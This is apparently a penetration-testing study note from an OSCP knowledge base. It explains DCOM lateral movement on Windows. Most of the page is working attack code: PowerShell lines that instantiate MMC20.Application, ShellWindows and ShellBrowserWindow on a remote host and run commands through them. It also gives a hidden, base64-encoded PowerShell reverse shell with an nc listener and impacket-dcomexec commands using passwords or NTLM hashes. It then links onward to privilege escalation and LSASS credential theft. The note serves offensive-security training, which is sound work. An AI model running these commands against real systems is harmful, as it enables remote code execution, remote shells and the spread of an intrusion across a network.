# DCOM

## When

You have **local admin** on a Windows host and want to execute a command remotely without PsExec, WMI or WinRM.

## Goal

Instantiate a COM object on the remote host and use one of its methods to start a process.

## How it works

**COM** (Component Object Model) lets software components interact, in the same process or across processes. **DCOM** is the same mechanism across machines: the client asks the remote host to create an object, then calls its methods.

Some built-in COM objects expose a method that runs a command. The classic one is the **MMC Application Object** (`MMC20.Application`), which exposes `ExecuteShellCommand` under `Document.ActiveView`.

```text
Port 135 (RPC endpoint mapper) + a dynamic high port
Needs local admin on the target
Needs DCOM enabled (default on Windows)
```

> DCOM leaves less on disk than PsExec: no service binary, no service created. The process starts as a child of the COM server.

> `CreateInstance` uses the **current user's** credentials. Run it from a session that already has admin on the target, or from a domain-joined host as that user.

## Attack

### 1. Instantiate the object

```powershell
$dcom = [System.Activator]::CreateInstance([type]::GetTypeFromProgID("MMC20.Application.1","<target-ip>"))
```

> `GetTypeFromProgID` resolves the class on the **remote** host. If this line fails, the credential is not admin there, or DCOM is blocked.

### 2. Run a command

```powershell
$dcom.Document.ActiveView.ExecuteShellCommand("cmd",$null,"/c whoami > C:\Windows\Temp\out.txt","7")
```

> Arguments: executable, directory (`$null` = current), parameters, window state (`7` = minimized). The command runs on the target, not locally.

### 3. Reverse shell

```powershell
$dcom.Document.ActiveView.ExecuteShellCommand("powershell",$null,"-nop -w hidden -e <base64>","7")
```

```shell
nc -lvnp <port>
```

> Generate the base64 with [[OSCP/TTP/🧩 Pre-exploitation/Shells/Windows/Windows Shells|Windows Shells]] or `msfvenom -f powershell`. The payload must be UTF-16LE base64 for `-e`.

### 4. Other COM objects

```powershell
# ShellWindows
$com = [Activator]::CreateInstance([Type]::GetTypeFromCLSID("9BA05972-F6A8-11CF-A442-00A0C90A8F39","<target-ip>"))
$item = $com.Item()
$item.Document.Application.ShellExecute("cmd.exe","/c whoami","C:\Windows\System32",$null,0)

# ShellBrowserWindow
$com = [Activator]::CreateInstance([Type]::GetTypeFromCLSID("C08AFD90-F2A1-11D1-8455-00A0C91F3880","<target-ip>"))
$com.Document.Application.ShellExecute("cmd.exe","/c whoami","C:\Windows\System32",$null,0)
```

> Different objects, same idea. If `MMC20.Application` is blocked, try these.

## From Kali

```shell
impacket-dcomexec <domain>/<user>:'<pass>'@<ip> "whoami"
impacket-dcomexec -hashes :<ntlm> <domain>/<user>@<ip> "whoami"
```

> Impacket implementation, no PowerShell needed. Uses a different COM object (`ShellWindows` by default).

## Next

| Finding | Go to |
| --- | --- |
| Command executed | reverse shell, then privesc |
| DCOM blocked | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/WMI\|WMI]] or [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/WinRM\|WinRM]] |
| Need a shell | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Tools/PsExec\|PsExec]] |
| Credentials from the host | [[OSCP/TTP/🗄️ Active Directory/Credential Access/LSASS\|LSASS]] |

## Related

- [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/WMI|WMI]]
- [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/WinRM|WinRM]]
- [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Tools/PsExec|PsExec]]
- [[OSCP/TTP/🗄️ Active Directory/Playbook|Assumed Breach]]
